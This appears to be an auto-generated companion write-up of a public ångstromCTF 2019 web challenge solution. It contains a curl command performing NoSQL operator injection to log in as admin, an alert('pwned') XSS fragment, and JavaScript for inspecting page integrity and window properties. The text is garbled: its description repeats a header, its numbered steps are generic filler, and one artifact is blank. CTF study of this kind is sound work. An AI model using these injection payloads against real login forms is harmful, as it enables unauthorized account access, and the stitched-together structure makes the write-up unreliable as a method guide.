# Control You

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-27E2A994A3B7A37B`
> Repository: justcatthefish/ctf-writeups
> Original path: 2019-04-25-Angstrom2019/web/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/web/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2019 04 25 Angstrom 2019
**Difficulty:** 

## Description

ångstromCTF 2019 -- quick write-ups by @terjanq (Web) ===

## Concept

ångstromCTF 2019 -- quick write-ups by @terjanq (Web) ===

## Objective

Reproduce the documented solution for Control You and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl -i https://nosequels.2019.chall.actf.co/login \
-H 'Content-type: application/json' \
-d '{"username": "admin", "password": {"$gt": "a"}}' \
-H 'Cookie: token=<REDACTED_SECRET>'
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** {"username": "admin", "password": {"$gt": "a"}} -> true
{"username": "admin", "password": {"$gt": "z"}} -> false

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:

	
		
		
		
	
	
		test_post
		alert('pwned')

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```javascript
function checksum (element) {
	var string = ''
	string += (element.attributes ? element.attributes.length : 0) + '|'
	for (var i = 0; i < (element.attributes ? element.attributes.length : 0); i++) {
		string += element.attributes[i].name + ':' + element.attributes[i].value + '|'
	}
	string += (element.childNodes ? element.childNodes.length : 0) + '|'
	for (var i = 0; i < (element.childNodes ? element.childNodes.length : 0); i++) {
		string += checksum(element.childNodes[i]) + '|'
	}
	return CryptoJS.SHA512(string).toString(CryptoJS.enc.Hex)
}
var request = new XMLHttpRequest()
request.open('GET', location.href, false)
request.send(null)
if (checksum((new DOMParser()).parseFromString(request.responseText, 'text/html')) !== document.doctype.systemId) {
	document.documentElement.remove()
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```javascript
var name = Object.getOwnPropertyNames(window).filter(x=>x.indexOf('admin')!=-1)[0];
```

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2019-04-25-Angstrom2019/web/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/web/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
